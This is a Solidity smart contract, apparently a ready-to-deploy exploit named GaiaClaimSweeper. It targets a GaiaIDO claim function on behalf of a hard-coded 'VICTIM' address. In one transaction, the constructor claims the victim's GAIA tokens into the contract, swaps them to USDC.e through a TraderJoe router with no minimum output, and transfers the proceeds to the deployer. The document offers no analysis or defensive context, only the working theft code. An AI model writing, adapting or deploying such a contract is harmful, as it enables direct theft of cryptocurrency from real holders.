// SPDX-License-Identifier: MIT
pragma solidity ^0.8.18;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IRouterTJ {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline
    ) external;
}
interface IGaiaIDO {
    function claim(address _recipient) external;
    function purchasedAmount(address) external view returns (uint256);
    function finalized() external view returns (bool);
}

/// @notice Atomic one-transaction sweeper: constructor calls GaiaIDO.claim(victim)
///         (which sends the victim's GAIA to this contract because msg.sender == contract),
///         approves the TraderJoe router, swaps GAIA -> USDC.e, and returns USDC.e to deployer.
///         The constructor reverts atomically if any step fails (no partial state).
contract GaiaClaimSweeper {
    address constant GAIA   = 0x9f6aEDcA032b1092E08b848FC9D6F29139370837;
    address constant VICTIM = 0xe25C0E141b98A5a449fbd70CFDA45F6088486C74;
    address constant IDO    = 0x86792a4e48C4234Ce9a9B79279fe3006c632FDE3;
    address constant USDCe  = 0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664;
    address constant ROUTER = 0x60aE616a2155Ee3d9A68541Ba4544862310933d4;

    event Swept(uint256 gaiaClaimed, uint256 usdcOut);

    constructor() {
        IGaiaIDO(IDO).claim(VICTIM);
        uint256 bal = IERC20(GAIA).balanceOf(address(this));
        IERC20(GAIA).approve(ROUTER, bal);
        address[] memory path = new address[](2);
        path[0] = GAIA; path[1] = USDCe;
        IRouterTJ(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            bal, 0, path, address(this), block.timestamp
        );
        uint256 out = IERC20(USDCe).balanceOf(address(this));
        IERC20(USDCe).transfer(msg.sender, out);
        emit Swept(bal, out);
    }
}
